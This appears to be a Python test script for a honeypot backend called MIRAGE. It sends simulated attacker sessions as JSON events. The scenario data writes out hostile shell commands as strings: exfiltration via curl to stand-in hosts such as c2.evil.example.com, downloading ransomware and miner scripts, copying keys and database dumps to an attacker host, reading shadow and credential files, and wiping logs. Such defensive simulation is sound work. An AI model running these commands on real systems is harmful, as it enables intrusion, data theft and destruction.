#!/usr/bin/env python3
# tests/simulate.py
# Author: 4f4d
#
# Simulates realistic multi-phase attack scenarios against the MIRAGE backend.
# Each run picks a random scenario with unique IP and session.
# Commands progress through MIRAGE protocol stages.
# Usage: python3 tests/simulate.py [backend_url]

import json
import time
import uuid
import sys
import random
import urllib.request
import urllib.error
from datetime import datetime, timezone

BASE = sys.argv[1] if len(sys.argv) > 1 else "http://localhost:8000"
session_id = str(uuid.uuid4())[:8]

# ── Realistic public IP pools (per geography) ─────────────────────────────
IP_POOLS = {
    "russia":   ["194.26.29.103", "45.155.205.78", "185.220.101.34"],
    "china":    ["103.224.80.50", "61.177.172.91", "222.186.30.112"],
    "usa":      ["45.33.32.156", "198.51.100.23", "23.129.64.100"],
    "germany":  ["91.240.118.172", "185.130.44.108", "46.166.139.111"],
    "brazil":   ["189.112.45.67", "200.98.134.22", "170.84.21.156"],
    "india":    ["122.176.45.89", "103.17.108.91", "49.36.178.200"],
    "tor_exit": ["77.247.181.162", "185.220.100.252", "171.25.193.20"],
}

# ── Attack Scenarios ──────────────────────────────────────────────────────

SCENARIOS = [
    {
        "name": "APT Data Exfiltration",
        "region": "china",
        "description": "Methodical APT operator performing reconnaissance, privilege escalation, and staged data exfiltration",
        "phases": [
            {
                "protocol": "mirage_svc",
                "events": [
                    {"event_type": "login.failed",  "severity": "medium", "username": "admin",   "password": "admin123"},
                    {"event_type": "login.failed",  "severity": "medium", "username": "root",    "password": "P@ssw0rd"},
                    {"event_type": "login.failed",  "severity": "medium", "username": "root",    "password": "toor"},
                    {"event_type": "login.success", "severity": "high",   "username": "root",    "password": "root123"},
                ]
            },
            {
                "protocol": "dormammu",
                "events": [
                    {"event_type": "command.input", "severity": "high",     "command": "whoami"},
                    {"event_type": "command.input", "severity": "high",     "command": "id"},
                    {"event_type": "command.input", "severity": "high",     "command": "uname -a"},
                    {"event_type": "command.input", "severity": "high",     "command": "cat /etc/passwd"},
                    {"event_type": "command.input", "severity": "high",     "command": "cat /etc/shadow"},
                    {"event_type": "command.input", "severity": "high",     "command": "ls -la /root/.ssh/"},
                    {"event_type": "command.input", "severity": "high",     "command": "cat /root/.bash_history"},
                    {"event_type": "command.input", "severity": "critical", "command": "find / -perm -4000 -type f 2>/dev/null"},
                    {"event_type": "command.input", "severity": "high",     "command": "ps aux | grep -v grep"},
                    {"event_type": "command.input", "severity": "high",     "command": "netstat -tlnp"},
                ]
            },
            {
                "protocol": "hydra",
                "events": [
                    {"event_type": "command.input", "severity": "critical", "command": "nmap -sV -sC 10.0.1.0/24"},
                    {"event_type": "command.input", "severity": "critical", "command": "nmap -p 22,80,443,3306 10.0.1.5"},
                    {"event_type": "command.input", "severity": "high",     "command": "ssh root@10.0.1.5"},
                ]
            },
            {
                "protocol": "canary",
                "events": [
                    {"event_type": "command.input", "severity": "critical", "command": "tar czf /tmp/exfil.tar.gz /etc/ /var/log/ /home/"},
                    {"event_type": "command.input", "severity": "critical", "command": "base64 -w0 /tmp/exfil.tar.gz > /tmp/exfil.b64"},
                    {"event_type": "command.input", "severity": "critical", "command": "curl -X POST -d @/tmp/exfil.b64 http://c2.evil.example.com/upload"},
                    {"event_type": "canary.triggered", "severity": "critical", "command": "cat /root/credentials.txt", "raw": {"token_id": str(uuid.uuid4())[:16], "token_type": "db_config", "file_path": "/root/credentials.txt"}},
                ]
            },
        ]
    },
    {
        "name": "Crypto Mining Bot",
        "region": "russia",
        "description": "Automated bot deploying XMRig cryptocurrency miner with persistence mechanisms",
        "phases": [
            {
                "protocol": "mirage_svc",
                "events": [
                    {"event_type": "login.failed", "severity": "medium", "username": "root", "password": "123456"},
                    {"event_type": "login.failed", "severity": "medium", "username": "root", "password": "password"},
                    {"event_type": "login.failed", "severity": "medium", "username": "root", "password": "admin"},
                    {"event_type": "login.failed", "severity": "medium", "username": "root", "password": "root"},
                    {"event_type": "login.failed", "severity": "medium", "username": "root", "password": "letmein"},
                    {"event_type": "login.success", "severity": "high",  "username": "root", "password": "toor"},
                ]
            },
            {
                "protocol": "dormammu",
                "events": [
                    {"event_type": "command.input", "severity": "high",     "command": "whoami && id"},
                    {"event_type": "command.input", "severity": "high",     "command": "curl -s http://pool.minexmr.com/setup.sh -o /tmp/setup.sh"},
                    {"event_type": "command.input", "severity": "high",     "command": "chmod +x /tmp/setup.sh"},
                    {"event_type": "command.input", "severity": "critical", "command": "wget http://download.c3pool.com/xmrig_setup/raw/master/setup_c3pool_miner.sh -O /tmp/c3.sh"},
                    {"event_type": "command.input", "severity": "critical", "command": "bash /tmp/c3.sh"},
                    {"event_type": "command.input", "severity": "critical", "command": "nohup ./xmrig -o stratum+tcp://pool.minexmr.com:4444 -u 48edfHu7V9Z84YzzMa6fUueoELZ9ZRXq9VetWzYGzKt52XU5xvqgzYnDK9URnRhJMEzLgXD"},
                    {"event_type": "command.input", "severity": "critical", "command": "crontab -l | { cat; echo '*/5 * * * * /tmp/xmrig --donate-level 1'; } | crontab -"},
                    {"event_type": "command.input", "severity": "high",     "command": "echo '#!/bin/bash\\n/tmp/xmrig &' > /etc/rc.local && chmod +x /etc/rc.local"},
                ],
            },
        ]
    },
    {
        "name": "Network Reconnaissance & Pivot",
        "region": "germany",
        "description": "Intermediate attacker scanning internal network and attempting lateral movement via SSH",
        "phases": [
            {
                "protocol": "mirage_svc",
                "events": [
                    {"event_type": "login.failed",  "severity": "medium", "username": "ubuntu", "password": "ubuntu"},
                    {"event_type": "login.success", "severity": "high",   "username": "root",   "password": "changeme"},
                ]
            },
            {
                "protocol": "dormammu",
                "events": [
                    {"event_type": "command.input", "severity": "high", "command": "whoami"},
                    {"event_type": "command.input", "severity": "high", "command": "cat /proc/cpuinfo | head -20"},
                    {"event_type": "command.input", "severity": "high", "command": "free -m"},
                    {"event_type": "command.input", "severity": "high", "command": "df -h"},
                    {"event_type": "command.input", "severity": "high", "command": "ip addr show"},
                    {"event_type": "command.input", "severity": "high", "command": "arp -a"},
                ]
            },
            {
                "protocol": "hydra",
                "events": [
                    {"event_type": "command.input", "severity": "critical", "command": "nmap -sn 10.0.1.0/24"},
                    {"event_type": "command.input", "severity": "critical", "command": "nmap -sV -p 1-1000 10.0.1.1"},
                    {"event_type": "command.input", "severity": "critical", "command": "nmap -sV -p 1-1000 10.0.1.5"},
                    {"event_type": "command.input", "severity": "critical", "command": "nmap -A 10.0.1.10"},
                    {"event_type": "command.input", "severity": "critical", "command": "hydra -l root -P /usr/share/wordlists/rockyou.txt ssh://10.0.1.5"},
                    {"event_type": "command.input", "severity": "critical", "command": "ssh -o StrictHostKeyChecking=no root@10.0.1.5"},
                    {"event_type": "command.input", "severity": "critical", "command": "ssh -o StrictHostKeyChecking=no root@10.0.1.10"},
                ]
            },
        ]
    },
    {
        "name": "Ransomware Precursor",
        "region": "tor_exit",
        "description": "Ransomware operator disabling defenses, killing databases, and preparing encryption payload",
        "phases": [
            {
                "protocol": "mirage_svc",
                "events": [
                    {"event_type": "login.failed",  "severity": "medium", "username": "root",  "password": "qwerty"},
                    {"event_type": "login.failed",  "severity": "medium", "username": "root",  "password": "abc123"},
                    {"event_type": "login.success", "severity": "high",   "username": "root",  "password": "r00t!@#"},
                ]
            },
            {
                "protocol": "dormammu",
                "events": [
                    {"event_type": "command.input", "severity": "high",     "command": "whoami && hostname"},
                    {"event_type": "command.input", "severity": "high",     "command": "systemctl stop firewalld"},
                    {"event_type": "command.input", "severity": "high",     "command": "systemctl disable firewalld"},
                    {"event_type": "command.input", "severity": "high",     "command": "iptables -F"},
                    {"event_type": "command.input", "severity": "critical", "command": "killall -9 mysqld postgres redis-server"},
                    {"event_type": "command.input", "severity": "critical", "command": "wget http://darknet.evil.example.com/locker.elf -O /tmp/locker"},
                    {"event_type": "command.input", "severity": "critical", "command": "chmod +x /tmp/locker"},
                    {"event_type": "command.input", "severity": "critical", "command": "find /home /var/www /opt -name '*.sql' -o -name '*.csv' -o -name '*.xlsx' | head -50"},
                    {"event_type": "command.input", "severity": "critical", "command": "echo 'YOUR FILES HAVE BEEN ENCRYPTED. Send 2 BTC to bc1q...' > /etc/motd"},
                ]
            },
            {
                "protocol": "canary",
                "events": [
                    {"event_type": "canary.triggered", "severity": "critical", "command": "cat /var/www/html/.env", "raw": {"token_id": str(uuid.uuid4())[:16], "token_type": "db_config", "file_path": "/var/www/html/.env"}},
                    {"event_type": "command.input", "severity": "critical", "command": "cat /root/aws_keys.txt"},
                ]
            },
        ]
    },
    {
        "name": "Insider Credential Theft",
        "region": "usa",
        "description": "Compromised insider account exfiltrating SSH keys and database credentials",
        "phases": [
            {
                "protocol": "mirage_svc",
                "events": [
                    {"event_type": "login.success", "severity": "high", "username": "devops", "password": "Summer2026!"},
                ]
            },
            {
                "protocol": "dormammu",
                "events": [
                    {"event_type": "command.input", "severity": "high",     "command": "whoami"},
                    {"event_type": "command.input", "severity": "high",     "command": "sudo su -"},
                    {"event_type": "command.input", "severity": "high",     "command": "cat /etc/shadow"},
                    {"event_type": "command.input", "severity": "critical", "command": "find / -name 'id_rsa' -o -name '*.pem' 2>/dev/null"},
                    {"event_type": "command.input", "severity": "critical", "command": "cat /home/devops/.ssh/id_rsa"},
                    {"event_type": "command.input", "severity": "critical", "command": "cat /opt/app/.env"},
                    {"event_type": "command.input", "severity": "critical", "command": "grep -r 'password' /opt/app/config/"},
                    {"event_type": "command.input", "severity": "critical", "command": "mysqldump -u root -p'DbP@ss123' --all-databases > /tmp/all_db.sql"},
                ]
            },
            {
                "protocol": "hydra",
                "events": [
                    {"event_type": "command.input", "severity": "critical", "command": "scp /tmp/all_db.sql attacker@198.51.100.99:/loot/"},
                    {"event_type": "command.input", "severity": "critical", "command": "rsync -avz /home/devops/.ssh/ attacker@198.51.100.99:/keys/"},
                ]
            },
            {
                "protocol": "canary",
                "events": [
                    {"event_type": "canary.triggered", "severity": "critical", "command": "cat /root/.aws/credentials", "raw": {"token_id": str(uuid.uuid4())[:16], "token_type": "aws_creds", "file_path": "/root/.aws/credentials"}},
                    {"event_type": "command.input", "severity": "critical", "command": "rm -rf /var/log/auth.log /var/log/syslog"},
                    {"event_type": "command.input", "severity": "high",     "command": "history -c && exit"},
                ]
            }
        ]
    },
]


def send_event(payload):
    """Send a single event to the backend and return the HTTP status."""
    data = json.dumps(payload).encode("utf-8")
    req = urllib.request.Request(
        f"{BASE}/event",
        data=data,
        headers={"Content-Type": "application/json"},
        method="POST",
    )
    try:
        with urllib.request.urlopen(req) as resp:
            return resp.status
    except urllib.error.HTTPError as err:
        return err.code
    except urllib.error.URLError as err:
        print(f"  [ERROR] Backend unreachable: {err.reason}")
        sys.exit(1)


def main():
    scenario = random.choice(SCENARIOS)
    region   = scenario["region"]
    ip       = random.choice(IP_POOLS[region])

    print(f"\n{'='*60}")
    print(f"  MIRAGE Attack Simulation")
    print(f"  Scenario:   {scenario['name']}")
    print(f"  Attacker:   {ip} ({region.upper()})")
    print(f"  Session:    {session_id}")
    print(f"  Description: {scenario['description']}")
    print(f"{'='*60}\n")

    event_num = 0
    for phase in scenario["phases"]:
        proto = phase["protocol"]
        print(f"  ── Protocol: {proto.upper()} {'─'*40}")

        for e in phase["events"]:
            event_num += 1
            payload = {
                "event_id":        str(uuid.uuid4()),
                "session_id":      session_id,
                "timestamp":       datetime.now(timezone.utc).isoformat(),
                "src_ip":          ip,
                "src_port":        random.randint(40000, 65535),
                "dst_port":        22 if proto in ("mirage_svc", "dormammu") else 80,
                "protocol":        "ssh" if proto in ("mirage_svc", "dormammu") else "tcp",
                "active_protocol": proto,
                **e,
            }

            status = send_event(payload)
            sev    = e["severity"].upper()
            detail = e.get("command", e["event_type"])
            print(f"  {event_num:>3}. [{sev:>8}] {detail[:60]:<60} → {status}")
            time.sleep(random.uniform(1.0, 2.0))  # Realistic timing gaps

    print(f"\n{'='*60}")
    print(f"  ✅ Simulation complete. {event_num} events sent.")
    print(f"  📊 Report:      {BASE}/report/{session_id}")
    print(f"  📄 PDF Report:  {BASE}/report/{session_id}/pdf")
    print(f"  💾 Export JSON:  {BASE}/export/events?session_id={session_id}")
    print(f"{'='*60}\n")


if __name__ == "__main__":
    main()
